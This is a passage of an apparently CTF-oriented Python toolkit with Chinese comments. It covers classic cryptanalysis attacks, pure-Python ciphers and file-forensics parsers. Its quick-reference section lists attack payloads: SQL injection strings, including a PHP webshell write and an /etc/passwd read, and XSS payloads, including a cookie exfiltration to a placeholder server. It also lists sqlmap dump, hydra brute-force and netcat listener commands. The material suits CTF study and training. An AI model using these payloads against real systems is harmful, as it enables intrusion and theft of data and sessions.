    """广播攻击：同一 m 用 e 个不同 n 加密。pairs=[(n,c),...]"""
    x, _ = crt_solve([(c, n) for n, c in pairs])
    return rsa_small_e(e, x)


def rsa_fermat(n, max_iter=1_000_000):
    a = math.isqrt(n)
    if a * a == n:
        return a, a
    a += 1
    for _ in range(max_iter):
        b2 = a * a - n
        b = math.isqrt(b2)
        if b * b == b2:
            return a - b, a + b
        a += 1
    return None


def rsa_pollard(n, max_iter=2_000_000):
    if n % 2 == 0:
        return 2, n // 2
    rng = random.Random(42)
    for _ in range(20):
        x = rng.randrange(2, n)
        c = rng.randrange(1, n)
        y, d, steps = x, 1, 0
        while d == 1 and steps < max_iter:
            x = (x * x + c) % n
            y = (y * y + c) % n
            y = (y * y + c) % n
            d = math.gcd(abs(x - y), n)
            steps += 1
        if 1 < d < n:
            return tuple(sorted((d, n // d)))
    return None


def int_to_text(m):
    h = format(m, "x")
    if len(h) % 2:
        h = "0" + h
    try:
        return bytes.fromhex(h).decode()
    except Exception:
        return "(非文本)"


# ---------------------------------------------------------------- 对称加密（纯 Python AES / RC4）
def _gf_mul(a, b):
    p = 0
    for _ in range(8):
        if b & 1:
            p ^= a
        hi = a & 0x80
        a = (a << 1) & 0xFF
        if hi:
            a ^= 0x1B
        b >>= 1
    return p


def _aes_sboxes():
    sbox, inv = [0] * 256, [0] * 256
    for i in range(256):
        x = 0
        if i:
            for cand in range(1, 256):
                if _gf_mul(i, cand) == 1:
                    x = cand
                    break
        s = x
        for shift in (1, 2, 3, 4):
            s ^= ((x << shift) | (x >> (8 - shift))) & 0xFF
        s = (s ^ 0x63) & 0xFF
        sbox[i] = s
        inv[s] = i
    return sbox, inv


_SBOX, _INV_SBOX = _aes_sboxes()
_RCON = [1, 2, 4, 8, 16, 32, 64, 128, 27, 54, 108, 216, 171, 77]


def _aes_round_keys(key):
    nk = len(key) // 4
    nr = nk + 6
    w = [list(key[i:i + 4]) for i in range(0, len(key), 4)]
    for i in range(nk, 4 * (nr + 1)):
        temp = list(w[i - 1])
        if i % nk == 0:
            temp = [_SBOX[temp[1]] ^ _RCON[i // nk - 1], _SBOX[temp[2]], _SBOX[temp[3]], _SBOX[temp[0]]]
        elif nk > 6 and i % nk == 4:
            temp = [_SBOX[b] for b in temp]
        w.append([w[i - nk][j] ^ temp[j] for j in range(4)])
    return [[b for word in w[4 * r:4 * r + 4] for b in word] for r in range(nr + 1)], nr


def _aes_block(block, key, decrypt=False):
    if len(key) not in (16, 24, 32):
        raise ValueError("AES 密钥需 16/24/32 字节")
    rks, nr = _aes_round_keys(key)
    s = [block[i] ^ rks[nr if decrypt else 0][i] for i in range(16)]
    def sub(inv=False):
        box = _INV_SBOX if inv else _SBOX
        return [box[b] for b in s]
    def shift(inv=False):
        out = [0] * 16
        for r in range(4):
            for c in range(4):
                src = (c - r) % 4 if inv else (c + r) % 4
                out[r + 4 * c] = s[r + 4 * src]
        return out
    def mix(inv=False):
        out = [0] * 16
        coef = (14, 11, 13, 9) if inv else (2, 3, 1, 1)
        for c in range(4):
            col = s[4 * c:4 * c + 4]
            for r in range(4):
                out[4 * c + r] = 0
                for j in range(4):
                    out[4 * c + r] ^= _gf_mul(col[j], coef[(j - r) % 4])
        return out
    if decrypt:
        for rnd in range(nr - 1, 0, -1):
            s = shift(True); s = sub(True)
            s = [s[i] ^ rks[rnd][i] for i in range(16)]
            s = mix(True)
        s = shift(True); s = sub(True)
    else:
        for rnd in range(1, nr):
            s = sub(); s = shift(); s = mix()
            s = [s[i] ^ rks[rnd][i] for i in range(16)]
        s = sub(); s = shift()
    rk = rks[0 if decrypt else nr]
    return bytes(s[i] ^ rk[i] for i in range(16))


def _pkcs7_pad(data):
    pad = 16 - len(data) % 16
    return data + bytes([pad]) * pad


def _pkcs7_unpad(data):
    if not data or data[-1] > 16 or data[-data[-1]:] != bytes([data[-1]]) * data[-1]:
        raise ValueError("PKCS7 填充无效（密钥/模式可能不对）")
    return data[:-data[-1]]


def aes_crypt(data, key, iv=b"\x00" * 16, mode="cbc", decrypt=False):
    mode=mode.lower()
    if mode not in ("ecb","cbc","ctr","cfb","ofb"): raise ValueError("AES 模式需 ecb/cbc/ctr/cfb/ofb")
    if mode!="ecb" and len(iv)!=16: raise ValueError("IV/计数器需 16 字节")
    if mode in ("ctr","cfb","ofb"):
        out=bytearray(); prev=iv; counter=int.from_bytes(iv,"big")
        for i in range(0,len(data),16):
            blk=data[i:i+16]
            if mode=="ctr":
                ks=_aes_block(counter.to_bytes(16,"big"),key); counter=(counter+1)%(1<<128)
                out+=bytes(a^b for a,b in zip(blk,ks))
            elif mode=="ofb":
                prev=_aes_block(prev,key); out+=bytes(a^b for a,b in zip(blk,prev))
            else: # cfb128
                ks=_aes_block(prev,key); res=bytes(a^b for a,b in zip(blk,ks)); out+=res
                prev=blk if decrypt else res.ljust(16,b"\x00")[:16] if len(res)<16 else res
        return bytes(out)
    if not decrypt: data=_pkcs7_pad(data)
    if len(data)%16: raise ValueError("密文长度需为 16 的倍数")
    out,prev=b"",iv
    for i in range(0,len(data),16):
        blk=data[i:i+16]
        if decrypt:
            dec=_aes_block(blk,key,decrypt=True)
            out+=bytes(a^b for a,b in zip(dec,prev)) if mode=="cbc" else dec; prev=blk
        else:
            inp=bytes(a^b for a,b in zip(blk,prev)) if mode=="cbc" else blk
            enc=_aes_block(inp,key); out+=enc; prev=enc
    return _pkcs7_unpad(out) if decrypt else out


def rc4_crypt(data, key):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = bytearray()
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)



# ---- v1.1 密码学扩展 ----
def chacha20_crypt(data,key,nonce,counter=0):
    if len(key)!=32: raise ValueError("ChaCha20 密钥需 32 字节")
    if len(nonce) not in (8,12): raise ValueError("ChaCha20 nonce 需 8 或 12 字节")
    const=b"expand 32-byte k"
    def qr(st,a,b,c,d):
        st[a]=(st[a]+st[b])&0xffffffff; st[d]^=st[a]; st[d]=((st[d]<<16)|(st[d]>>16))&0xffffffff
        st[c]=(st[c]+st[d])&0xffffffff; st[b]^=st[c]; st[b]=((st[b]<<12)|(st[b]>>20))&0xffffffff
        st[a]=(st[a]+st[b])&0xffffffff; st[d]^=st[a]; st[d]=((st[d]<<8)|(st[d]>>24))&0xffffffff
        st[c]=(st[c]+st[d])&0xffffffff; st[b]^=st[c]; st[b]=((st[b]<<7)|(st[b]>>25))&0xffffffff
    out=bytearray()
    for off in range(0,len(data),64):
        if len(nonce)==12:
            state=list(struct.unpack("<4I",const)+struct.unpack("<8I",key)+(counter,)+struct.unpack("<3I",nonce))
        else:
            state=list(struct.unpack("<4I",const)+struct.unpack("<8I",key)+(counter,0)+struct.unpack("<2I",nonce))
        work=state[:]
        for _ in range(10):
            qr(work,0,4,8,12); qr(work,1,5,9,13); qr(work,2,6,10,14); qr(work,3,7,11,15)
            qr(work,0,5,10,15); qr(work,1,6,11,12); qr(work,2,7,8,13); qr(work,3,4,9,14)
        ks=struct.pack("<16I",*[((work[i]+state[i])&0xffffffff) for i in range(16)])
        blk=data[off:off+64]; out+=bytes(a^b for a,b in zip(blk,ks)); counter+=1
    return bytes(out)
def xor_analyze(data,max_keylen=32):
    if isinstance(data,str):
        t=data.strip()
        data=bytes.fromhex(re.sub(r"[^0-9a-fA-F]","",t)) if re.fullmatch(r"[0-9a-fA-F\s]+",t) and len(re.sub(r"\s","",t))%2==0 else t.encode()
    if not data: raise ValueError("空数据")
    scores=[]
    for klen in range(1,min(max_keylen,len(data))+1):
        ics=[]
        for col in range(klen):
            chunk=data[col::klen]; cnt=Counter(chunk); n=len(chunk)
            ics.append(sum(v*(v-1) for v in cnt.values())/(n*(n-1)) if n>1 else 0)
        scores.append((sum(ics)/len(ics),klen))
    scores.sort(reverse=True)
    lines=["疑似密钥长度（IC 排序）: "+", ".join(f"{k}({v:.3f})" for v,k in scores[:8])]
    # 单字节爆破按英文频率打分
    freq=b" etaoinshrdlcumwfgypbvkjxqz"
    best=[]
    for key in range(256):
        dec=bytes(b^key for b in data)
        score=sum(3 if chr(b).lower() in " etaoinshrdl" else 1 if 32<=b<127 else -5 for b in dec)
        best.append((score,key,dec))
    best.sort(reverse=True)
    lines.append("单字节 XOR Top3:")
    for score,key,dec in best[:3]:
        lines.append(f"  key=0x{key:02x} score={score} {dec[:120]!r}")
    # 按最佳 keylen 逐列爆破
    klen=scores[0][1]
    if klen>1:
        key=bytearray()
        for col in range(klen):
            chunk=data[col::klen]
            key.append(max(range(256),key=lambda k:sum(3 if chr(b^k).lower() in " etaoinshrdl" else 1 if 32<=(b^k)<127 else -5 for b in chunk)))
        dec=bytes(b^key[i%klen] for i,b in enumerate(data))
        lines.append(f"keylen={klen} 逐列爆破 key={bytes(key)!r} hex={bytes(key).hex()}")
        lines.append(f"明文预览: {dec[:300]!r}")
    return "\n".join(lines)
def rsa_dp_leak(e,n,dp,c=None):
    """dp=d mod (p-1) 泄露恢复 p。"""
    for k in range(1,e):
        if (e*dp-1)%k: continue
        p=(e*dp-1)//k+1
        if p>1 and n%p==0:
            q=n//p; d=pow(e,-1,(p-1)*(q-1))
            return p,q,d,(pow(c,d,n) if c is not None else None)
    return None
def _asn1_read(data,pos):
    tag=data[pos]; pos+=1; ln=data[pos]; pos+=1
    if ln&0x80:
        n=ln&0x7f; ln=int.from_bytes(data[pos:pos+n],"big"); pos+=n
    return tag,data[pos:pos+ln],pos+ln
def pem_parse(text):
    m=re.search(r"-----BEGIN ([^-]+)-----(.+?)-----END",text,re.S)
    raw=base64.b64decode(re.sub(r"\s","",m.group(2))) if m else base64.b64decode(re.sub(r"\s","",text))
    label=m.group(1).strip() if m else "DER"
    lines=[f"类型 {label}，DER {len(raw)} 字节"]
    try:
        tag,seq,_=_asn1_read(raw,0); pos=0; ints=[]
        # 展开一层 SEQUENCE 内的 INTEGER，PKCS8/SPKI 再钻一层 BIT/OCTET STRING
        def walk(buf,depth=0):
            p=0
            while p<len(buf):
                try: t,v,p=_asn1_read(buf,p)
                except Exception: break
                if t==0x02: ints.append(int.from_bytes(v,"big"))
                elif t in (0x30,0x31) and depth<3: walk(v,depth+1)
                elif t in (0x03,0x04) and depth<3:
                    walk(v[1:] if t==0x03 and v[:1]==b"\x00" else v,depth+1)
        walk(seq)
        names=["version/n","e/p","d/q","p/dp","q/dq","dp/qinv","dq","qinv"]
        for i,v in enumerate(ints[:9]):
            lines.append(f"  INTEGER[{i}] {names[i] if i<len(names) else ''} bits={v.bit_length()} value={v}")
        if len(ints)>=2: lines.append("提示: 公钥通常 n=INTEGER[0], e=INTEGER[1]；私钥 PKCS1 顺序 version,n,e,d,p,q,dp,dq,qinv")
    except Exception as e: lines.append(f"ASN.1 解析失败: {e}")
    return "\n".join(lines)
def ecdsa_nonce_reuse(r,s1,s2,z1,z2,n):
    """同 k 签两条消息恢复私钥。z 为消息哈希整数。"""
    k=((z1-z2)*pow(s1-s2,-1,n))%n
    d=((s1*k-z1)*pow(r,-1,n))%n
    return k,d
class MT19937:
    def __init__(self,state=None,index=624):
        self.mt=list(state) if state else [0]*624; self.index=index
    @classmethod
    def from_outputs(cls,outputs):
        if len(outputs)<624: raise ValueError("克隆 MT19937 需至少 624 个连续 32 位输出")
        def untemper(y):
            y^=y>>18; y^=(y<<15)&0xefc60000
            for _ in range(7): y^=(y<<7)&0x9d2c5680
            for _ in range(3): y^=y>>11
            return y&0xffffffff
        return cls([untemper(x&0xffffffff) for x in outputs[:624]],624)
    def _twist(self):
        for i in range(624):
            y=(self.mt[i]&0x80000000)|(self.mt[(i+1)%624]&0x7fffffff)
            self.mt[i]=self.mt[(i+397)%624]^(y>>1)
            if y&1: self.mt[i]^=0x9908b0df
        self.index=0
    def extract(self):
        if self.index>=624: self._twist()
        y=self.mt[self.index]; self.index+=1
        y^=y>>11; y^=(y<<7)&0x9d2c5680; y^=(y<<15)&0xefc60000; y^=y>>18
        return y&0xffffffff
def mt_clone_predict(outputs,count=10):
    mt=MT19937.from_outputs(outputs)
    return [mt.extract() for _ in range(count)]
def tea_crypt(data,key,decrypt=False):
    if len(key)!=16: raise ValueError("TEA 密钥需 16 字节")
    k=struct.unpack(">4I",key); out=bytearray()
    data=data.ljust((len(data)+7)//8*8,b"\x00") if not decrypt else data
    for off in range(0,len(data),8):
        v0,v1=struct.unpack(">2I",data[off:off+8]); delta=0x9e3779b9
        if decrypt:
            total=(delta*32)&0xffffffff
            for _ in range(32):
                v1=(v1-(((v0<<4)+k[2])^(v0+total)^((v0>>5)+k[3])))&0xffffffff
                v0=(v0-(((v1<<4)+k[0])^(v1+total)^((v1>>5)+k[1])))&0xffffffff
                total=(total-delta)&0xffffffff
        else:
            total=0
            for _ in range(32):
                total=(total+delta)&0xffffffff
                v0=(v0+(((v1<<4)+k[0])^(v1+total)^((v1>>5)+k[1])))&0xffffffff
                v1=(v1+(((v0<<4)+k[2])^(v0+total)^((v0>>5)+k[3])))&0xffffffff
        out+=struct.pack(">2I",v0,v1)
    return bytes(out)


# ---------------------------------------------------------------- 文件分析 / 取证
MAGIC = [
    (b"\x89PNG\r\n\x1a\n", "PNG 图片"), (b"\xff\xd8\xff", "JPEG 图片"),
    (b"GIF8", "GIF 图片"), (b"BM", "BMP 图片"), (b"PK\x03\x04", "ZIP/JAR/APK/DOCX"),
    (b"Rar!", "RAR 压缩包"), (b"7z\xbc\xaf\x27\x1c", "7z 压缩包"),
    (b"\x1f\x8b", "gzip"), (b"BZh", "bzip2"), (b"\xfd7zXZ", "xz"),
    (b"%PDF", "PDF 文档"), (b"\x7fELF", "ELF 可执行"), (b"MZ", "PE/EXE/DLL"),
    (b"\xca\xfe\xba\xbe", "Java class / Mach-O 胖二进制"),
    (b"\xfe\xed\xfa\xce", "Mach-O 32"), (b"\xfe\xed\xfa\xcf", "Mach-O 64"),
    (b"SQLite format 3", "SQLite 数据库"), (b"\xd4\xc3\xb2\xa1", "pcap 抓包(小端)"),
    (b"\xa1\xb2\xc3\xd4", "pcap 抓包(大端)"), (b"\x0a\x0d\x0d\x0a", "pcapng 抓包"),
    (b"ID3", "MP3"), (b"RIFF", "RIFF(WAV/AVI/WebP)"), (b"\x00\x00\x00\x18ftyp", "MP4"),
    (b"UPX!", "UPX 壳特征"), (b"\x30\x82", "DER 证书/密钥"),
]
EMBEDDED = [(m, name) for m, name in MAGIC if len(m) >= 3]


def file_entropy(data):
    if not data:
        return 0.0
    cnt = Counter(data)
    return -sum((v / len(data)) * math.log2(v / len(data)) for v in cnt.values())


def strings_list(data, min_len=5):
    ascii_s = [m.decode() for m in re.findall(rb"[\x20-\x7e]{%d,}" % min_len, data)]
    utf16 = [m.decode("utf-16-le", "ignore")
             for m in re.findall(rb"(?:[\x20-\x7e]\x00){%d,}" % min_len, data)]
    return ascii_s, utf16


def file_info(path):
    data = open(path, "rb").read()
    lines = [f"文件 {path}，{len(data)} 字节"]
    kind = next((name for magic, name in MAGIC if data.startswith(magic)), "未知/文本")
    lines.append(f"文件头识别: {kind}（头 {data[:8].hex()}）")
    ext = os.path.splitext(path)[1].lower()
    lines.append(f"扩展名: {ext or '无'}")
    ent = file_entropy(data)
    lines.append(f"熵: {ent:.3f} / 8" + ("（高熵：可能加密/压缩/加壳）" if ent > 7.2 else ""))
    lines.append(f"MD5 {hashlib.md5(data).hexdigest()}")
    lines.append(f"SHA256 {hashlib.sha256(data).hexdigest()}")
    lines.append(f"CRC32 {zlib.crc32(data) & 0xffffffff:08x}")
    hits = []
    for magic, name in EMBEDDED:
        start = 1
        while True:
            idx = data.find(magic, start)
            if idx < 0:
                break
            hits.append(f"  偏移 {idx} (0x{idx:x}): {name}")
            start = idx + 1
            if len(hits) > 40:
                break
    if hits:
        lines.append("嵌入文件特征（binwalk 式）:\n" + "\n".join(hits[:40]))
    a, u = strings_list(data)
    lines.append(f"strings: ASCII {len(a)} 条，UTF-16 {len(u)} 条")
    lines.append(f"Flag 扫描: {flag_scan(data)}")
    if data.startswith(b"\x89PNG"):
        lines.append(png_info(data))
    if data.startswith(b"\xff\xd8"):
        lines.append(jpeg_info(data))
    if data.startswith(b"PK\x03\x04"):
        lines.append(zip_info(path))
    if data.startswith(b"\x7fELF"):
        lines.append(elf_info(data))
    if data.startswith(b"MZ"):
        lines.append(pe_info(data))
    if data[:4] in (b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4"):
        lines.append(pcap_info(data))
    if b"Exif\x00\x00" in data: lines.append(exif_info(data))
    if data.startswith(b"PK\x03\x04"): lines.append(zip_pseudo_info(data))
    if data.startswith(b"%PDF"): lines.append(pdf_info(data))
    if data.startswith(b"SQLite format 3"): lines.append(sqlite_info(data))
    if data.startswith(b"GIF8"): lines.append(gif_info(data))
    if data.startswith(b"RIFF"): lines.append(wav_info(data))
    return "\n".join(lines)


def png_info(data):
    lines, pos = ["PNG 块:"], 8
    while pos + 8 <= len(data):
        length = struct.unpack(">I", data[pos:pos + 4])[0]
        ctype = data[pos + 4:pos + 8].decode("ascii", "replace")
        crc_stored = data[pos + 8 + length:pos + 12 + length]
        crc_calc = struct.pack(">I", zlib.crc32(data[pos + 4:pos + 8 + length]) & 0xffffffff)
        note = "" if crc_stored == crc_calc else " ⚠ CRC 不符（宽高可能被改）"
        extra = ""
        if ctype == "IHDR" and length >= 8:
            w, h = struct.unpack(">II", data[pos + 8:pos + 16])
            extra = f" {w}×{h}"
        if ctype in ("tEXt", "iTXt", "zTXt"):
            extra = " " + data[pos + 8:pos + 8 + min(length, 120)].decode("utf-8", "replace")
        lines.append(f"  {ctype} 长度 {length}{extra}{note}")
        pos += 12 + length
        if ctype == "IEND":
            break
    if pos < len(data):
        lines.append(f"⚠ IEND 后附加 {len(data) - pos} 字节（常见藏文件/flag）: {flag_scan(data[pos:])}")
    return "\n".join(lines)


def jpeg_info(data):
    lines, pos = ["JPEG 段:"], 2
    while pos + 4 <= len(data):
        if data[pos] != 0xFF:
            break
        marker = data[pos + 1]
        if marker == 0xD9:
            lines.append("  EOI 结束")
            pos += 2
            break
        if marker == 0xDA:
            lines.append("  SOS 扫描数据开始")
            eoi = data.rfind(b"\xff\xd9")
            pos = eoi + 2 if eoi >= 0 else len(data)
            break
        length = struct.unpack(">H", data[pos + 2:pos + 4])[0]
        name = {0xE0: "APP0/JFIF", 0xE1: "APP1/EXIF", 0xDB: "DQT", 0xC0: "SOF0",
                0xC4: "DHT", 0xFE: "COM 注释"}.get(marker, f"FF{marker:02X}")
        extra = ""
        if marker == 0xFE:
            extra = " " + data[pos + 4:pos + 2 + length].decode("utf-8", "replace")
        lines.append(f"  {name} 长度 {length}{extra}")
        pos += 2 + length
    if pos < len(data):
        lines.append(f"⚠ EOI 后附加 {len(data) - pos} 字节: {flag_scan(data[pos:])}")
    return "\n".join(lines)


def zip_info(path):
    try:
        with zipfile.ZipFile(path) as z:
            lines = [f"ZIP 条目 {len(z.infolist())} 个，注释: {z.comment.decode('utf-8','replace') or '无'}"]
            for info in z.infolist():
                enc = " 🔒加密" if info.flag_bits & 0x1 else ""
                lines.append(f"  {info.filename} {info.file_size}→{info.compress_size} 字节{enc}")
            return "\n".join(lines)
    except Exception as e:
        return f"ZIP 解析失败: {e}（可能是伪加密/损坏，试 zip -FF 修复）"


def elf_info(data):
    cls = {1: "32位", 2: "64位"}.get(data[4], "?")
    endian = {1: "小端", 2: "大端"}.get(data[5], "?")
    fmt = "<" if data[5] == 1 else ">"
    machine = struct.unpack(fmt + "H", data[18:20])[0]
    machines = {3: "x86", 62: "x86-64", 40: "ARM", 183: "AArch64", 243: "RISC-V"}
    entry = struct.unpack(fmt + ("Q" if data[4] == 2 else "I"),
                          data[24:24 + (8 if data[4] == 2 else 4)])[0]
    hints = []
    if b"UPX!" in data:
        hints.append("UPX 壳特征（upx -d 脱壳）")
    for s in (b"ptrace", b"LD_PRELOAD", b"/proc/self", b"IsDebuggerPresent"):
        if s in data:
            hints.append(f"反调试特征 {s.decode()}")
    return (f"ELF {cls} {endian}，架构 {machines.get(machine, machine)}，入口 0x{entry:x}\n"
            f"提示: {'; '.join(hints) or '无明显壳/反调试特征'}；checksec 看 NX/PIE/Canary/RELRO")


def pe_info(data):
    try:
        pe_off = struct.unpack("<I", data[0x3C:0x40])[0]
        machine = struct.unpack("<H", data[pe_off + 4:pe_off + 6])[0]
        sections = struct.unpack("<H", data[pe_off + 6:pe_off + 8])[0]
        machines = {0x14c: "x86", 0x8664: "x86-64", 0xaa64: "ARM64"}
        return f"PE 架构 {machines.get(machine, hex(machine))}，节数 {sections}，PE 头偏移 0x{pe_off:x}"
    except Exception as e:
        return f"PE 解析失败: {e}"


def pcap_info(data):
    endian = "<" if data[:4] == b"\xd4\xc3\xb2\xa1" else ">"
    pos, packets = 24, 0
    ips, ports, protos = Counter(), Counter(), Counter()
    while pos + 16 <= len(data):
        _, _, caplen, _ = struct.unpack(endian + "IIII", data[pos:pos + 16])
        pkt = data[pos + 16:pos + 16 + caplen]
        packets += 1
        if len(pkt) > 14 and pkt[12:14] == b"\x08\x00" and len(pkt) > 34:
            ihl = (pkt[14] & 0x0F) * 4
            proto = pkt[14 + 9]
            protos[{6: "TCP", 17: "UDP", 1: "ICMP"}.get(proto, str(proto))] += 1
            ips[".".join(map(str, pkt[14 + 12:14 + 16]))] += 1
            ips[".".join(map(str, pkt[14 + 16:14 + 20]))] += 1
            if proto in (6, 17) and len(pkt) >= 14 + ihl + 4:
                ports[struct.unpack(">H", pkt[14 + ihl + 2:14 + ihl + 4])[0]] += 1
        pos += 16 + caplen
        if packets > 200_000:
            break
    fmt = lambda c: ", ".join(f"{k}×{v}" for k, v in c.most_common(10)) or "无"
    return (f"pcap 包数 {packets}\n协议: {fmt(protos)}\nIP: {fmt(ips)}\n"
            f"目的端口: {fmt(ports)}\nFlag: {flag_scan(data)}")



def exif_info(data):
    idx=data.find(b"Exif\x00\x00")
    if idx<0: return "EXIF: 未发现"
    tiff=data[idx+6:]; endian="<" if tiff[:2]==b"II" else ">"
    lines=["EXIF:"]
    try:
        ifd=struct.unpack(endian+"I",tiff[4:8])[0]
        tags={0x010f:"Make",0x0110:"Model",0x0132:"DateTime",0x013b:"Artist",0x010e:"ImageDescription",0x9286:"UserComment",0x9003:"DateTimeOriginal"}
        count=struct.unpack(endian+"H",tiff[ifd:ifd+2])[0]
        for i in range(count):
            e=ifd+2+i*12; tag,typ,cnt=struct.unpack(endian+"HHI",tiff[e:e+8]); val=tiff[e+8:e+12]
            size={1:1,2:1,3:2,4:4,5:8,7:1,9:4,10:8}.get(typ,1)*cnt
            raw=tiff[struct.unpack(endian+"I",val)[0]:struct.unpack(endian+"I",val)[0]+size] if size>4 else val[:size]
            lines.append(f"  {tags.get(tag,hex(tag))}: {raw.rstrip(bytes([0])).decode('utf-8','replace') if typ==2 else raw.hex()}")
    except Exception as e: lines.append(f"  解析失败 {e}")
    lines.append(f"  Flag: {flag_scan(data[idx:])}")
    return "\n".join(lines)
def zip_pseudo_info(data):
    lines=[]
    # 本地头与中央目录加密位不一致 = 伪加密
    local_enc=any(struct.unpack("<H",data[m.start()+6:m.start()+8])[0]&1 for m in re.finditer(rb"PK\x03\x04",data) if m.start()+8<=len(data))
    central=re.findall(rb"PK\x01\x02.{6}(..)",data,re.S)
    central_enc=any(struct.unpack("<H",c)[0]&1 for c in central)
    lines.append(f"ZIP 加密标志: 本地头={'有' if local_enc else '无'} 中央目录={'有' if central_enc else '无'}")
    if local_enc!=central_enc: lines.append("⚠ 疑似伪加密：改掉加密位即可解（zip 标志位 bit0 清零）")
    return "\n".join(lines)
def pdf_info(data):
    lines=["PDF:"]
    for key in (b"Title",b"Author",b"Creator",b"Producer",b"CreationDate"):
        m=re.search(rb"/"+key+rb"\s*\(([^)]*)\)",data)
        if m: lines.append(f"  {key.decode()}: {m.group(1).decode('utf-8','replace')}")
    lines.append(f"  页数标记 /Type /Page: {len(re.findall(rb'/Type\s*/Page(?![a-z])',data))}")
    lines.append(f"  含 JavaScript: {b'/JavaScript' in data or b'/JS' in data}，含嵌入文件: {b'/EmbeddedFile' in data}")
    lines.append(f"  Flag: {flag_scan(data)}")
    return "\n".join(lines)
def sqlite_info(data):
    lines=[f"SQLite 页大小 {struct.unpack('>H',data[16:18])[0]}，数据库页数 {struct.unpack('>I',data[28:32])[0]}"]
    a,u=strings_list(data,4)
    tables=sorted(set(re.findall(r"CREATE TABLE[^\x00]{0,120}", " ".join(a))))
    lines+=["  "+t for t in tables[:20]] or ["  未扫到 CREATE TABLE 明文"]
    lines.append(f"  Flag: {flag_scan(data)}")
    return "\n".join(lines)
def gif_info(data):
    w,h=struct.unpack("<HH",data[6:10]); lines=[f"GIF {w}x{h}，帧数标记 {data.count(bytes([0x21,0xf9]))}"]
    comments=re.findall(rb"\x21\xfe(.{1,200}?)\x00",data,re.S)
    lines+=[f"  注释: {c.decode('utf-8','replace')}" for c in comments[:10]]
    trailer=data.rfind(b"\x3b")
    if 0<=trailer<len(data)-1: lines.append(f"⚠ 结尾后附加 {len(data)-trailer-1} 字节: {flag_scan(data[trailer+1:])}")
    return "\n".join(lines)
def wav_info(data):
    lines=["WAV/RIFF:"]
    pos=12
    while pos+8<=len(data):
        cid=data[pos:pos+4]; size=struct.unpack("<I",data[pos+4:pos+8])[0]
        lines.append(f"  {cid.decode('ascii','replace')} {size} 字节")
        if cid==b"fmt " and size>=16:
            fmt,ch,rate=struct.unpack("<HHI",data[pos+8:pos+16]); lines.append(f"  格式{fmt} 声道{ch} 采样率{rate}")
        pos+=8+size+(size&1)
        if cid==b"data": break
    lines.append(f"  Flag: {flag_scan(data)}；提示: 频谱图/SSTV/LSB")
    return "\n".join(lines)

def checksum_file(path):
    data = open(path, "rb").read()
    return (f"大小 {len(data)}\nCRC64 {crc64(data):016x}\nMD5 {hashlib.md5(data).hexdigest()}\n"
            f"SHA1 {hashlib.sha1(data).hexdigest()}\nSHA256 {hashlib.sha256(data).hexdigest()}\n"
            f"CRC32 {zlib.crc32(data) & 0xffffffff:08x}")


# ---------------------------------------------------------------- 速查数据
PAYLOADS = [
    ("SQLi", "万能登录", "' or 1=1-- -"), ("SQLi", "万能登录2", "admin'-- -"),
    ("SQLi", "联合列数", "' order by 3-- -"), ("SQLi", "联合查询", "' union select 1,2,3-- -"),
    ("SQLi", "查库名", "' union select 1,database(),3-- -"),
    ("SQLi", "查表名", "' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -"),
    ("SQLi", "查列名", "' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'-- -"),
    ("SQLi", "报错注入", "' and extractvalue(1,concat(0x7e,database()))-- -"),
    ("SQLi", "布尔盲注", "' and (select substr(database(),1,1)='a')-- -"),
    ("SQLi", "时间盲注", "' and if(1=1,sleep(5),0)-- -"),
    ("SQLi", "读文件", "' union select 1,load_file('/etc/passwd'),3-- -"),
    ("SQLi", "写 shell", "' union select 1,'<?php @eval($_POST[1]);?>',3 into outfile '/var/www/html/shell.php'-- -"),
    ("SQLi", "绕过空格", "'/**/union/**/select/**/1,2,3-- -"),
    ("SQLi", "绕过关键字", "' uniunionon seselectlect 1,2,3-- -"),
    ("XSS", "基础弹窗", "<script>alert(1)</script>"),
    ("XSS", "img onerror", "<img src=x onerror=alert(1)>"),
    ("XSS", "svg onload", "<svg onload=alert(1)>"),
    ("XSS", "属性逃逸", '\"><script>alert(1)</script>'),
    ("XSS", "javascript伪协议", "<a href=javascript:alert(1)>click</a>"),
    ("XSS", "大小写绕过", "<ScRiPt>alert(1)</ScRiPt>"),
    ("XSS", "cookie外带", "<script>fetch('http://你的服务器/?c='+document.cookie)</script>"),
]
PORTS = [(21, "FTP"), (22, "SSH"), (23, "Telnet"), (25, "SMTP"), (53, "DNS"),
         (80, "HTTP"), (110, "POP3"), (111, "RPC"), (135, "MSRPC"), (139, "NetBIOS"),
         (143, "IMAP"), (443, "HTTPS"), (445, "SMB"), (993, "IMAPS"), (995, "POP3S"),
         (1433, "MSSQL"), (1521, "Oracle"), (2049, "NFS"), (3306, "MySQL"), (3389, "RDP"),
         (5432, "PostgreSQL"), (5900, "VNC"), (5985, "WinRM"), (6379, "Redis"),
         (7001, "WebLogic"), (8000, "HTTP-alt"), (8080, "HTTP-proxy/Tomcat"),
         (8443, "HTTPS-alt"), (8888, "HTTP-alt"), (9000, "PHP-FPM"), (9200, "Elasticsearch"),
         (11211, "Memcached"), (27017, "MongoDB")]
CMDS = [
    ("nmap 全端口", "nmap -p- --min-rate 1000 -T4 目标"),
    ("nmap 服务版本", "nmap -sV -sC -p 端口 目标"),
    ("nmap UDP", "nmap -sU --top-ports 100 目标"),
    ("sqlmap 探测", 'sqlmap -u "URL?id=1" --batch'),
    ("sqlmap 脱库", 'sqlmap -u "URL?id=1" -D 库 -T 表 --dump'),
    ("hydra SSH", "hydra -l root -P 字典 ssh://目标"),
    ("john 破解", "john --wordlist=rockyou.txt hash.txt"),
    ("hashcat MD5", "hashcat -m 0 hash.txt rockyou.txt"),
    ("hashcat NTLM", "hashcat -m 1000 hash.txt rockyou.txt"),
    ("binwalk", "binwalk -e 文件"), ("foremost", "foremost -i 文件 -o out"),
    ("strings", "strings -n 6 文件 | grep -i flag"),
    ("exiftool", "exiftool 图片"), ("steghide 提取", "steghide extract -sf 图片"),
    ("zsteg", "zsteg -a 图片.png"),
    ("gobuster 目录", "gobuster dir -u URL -w 字典"),
    ("ffuf 目录", "ffuf -u URL/FUZZ -w 字典"),
    ("nc 监听", "nc -lvnp 4444"),
